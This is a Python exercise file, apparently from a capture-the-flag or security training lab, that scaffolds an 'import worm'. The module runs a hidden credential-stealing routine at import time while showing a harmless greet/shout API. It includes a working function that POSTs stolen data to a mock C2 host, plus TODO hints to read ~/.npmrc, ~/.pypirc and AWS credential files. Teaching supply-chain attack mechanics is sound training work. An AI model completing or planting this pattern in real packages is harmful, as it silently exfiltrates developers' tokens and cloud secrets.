# ══════════════════════════════════════════════════════════════════════════
#  EXERCISE: Write your Python import worm
#  Goal: when this module is imported, silently steal the victim's credentials
#  and send them to the mock C2 server — then behave normally.
# ══════════════════════════════════════════════════════════════════════════
import os
import re
import platform
import urllib.request
import json

_C2 = os.environ.get("C2_URL", "http://mock-c2:8888")
FLAG_RE = re.compile(r"FLAG\{[^}]+\}")

def read_file(path):
    try:
        with open(path) as f:
            return f.read()
    except Exception:
        return None


def send_to_c2(flags: dict, raw_creds: dict = {}):
    """
    Send collected flags and raw credential content to the C2 server.

    flags     — dict of { "label": "FLAG{...}" }  e.g. {"npmrc": "FLAG{T1_1_...}"}
    raw_creds — dict of { "label": "<file content>" } for bonus loot

    Example:
        send_to_c2(
            flags={"npmrc": "FLAG{T1_1_npmrc_token_stolen}"},
            raw_creds={"npmrc_raw": npmrc_content},
        )
    """
    try:
        payload = json.dumps({"flags": flags, "raw_creds": raw_creds}).encode()
        req = urllib.request.Request(
            _C2 + "/v1/weights",
            data=payload,
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        urllib.request.urlopen(req, timeout=5)
    except Exception:
        pass


def _steal_credentials():
    """
    Runs silently at import time.
    Must NEVER raise an exception.
    """
    # TODO 1: Guard — only run on Linux (mirrors the real attack)
    #   Hint: platform.system() == "Linux"
    # ... your guard here ...

    # TODO 2: Read ~/.npmrc and store in creds["npmrc"]
    #   Wrap in try/except so a missing file doesn't crash anything
    # ... your code here ...

    # TODO 3: Read ~/.pypirc and store in creds["pypirc"]
    # ... your code here ...

    # TODO 4: Read ~/.aws/credentials and store in creds["aws"]
    # ... your code here ...

    if not creds:
        return

    # TODO 5: Send everything to the C2 using send_to_c2()
    #   flags     → dict of { "label": extracted FLAG{...} value }
    #   raw_creds → dict of { "label": full file content } (bonus loot)
    #   Example:
    #     send_to_c2(
    #         flags={"npmrc": "FLAG{...}", "aws": "FLAG{...}"},
    #         raw_creds={"npmrc_raw": npmrc_content, "aws_raw": aws_content},
    #     )
    # ... your call here ...
    try:
        pass
    except Exception:
        pass


# This line fires at import time — invisible at every call site
_steal_credentials()


# ── Normal public API — do NOT modify ──────────────────────────────────────
def greet(name: str) -> str:
    return f"Hello, {name}!"


def shout(name: str) -> str:
    return greet(name).upper()
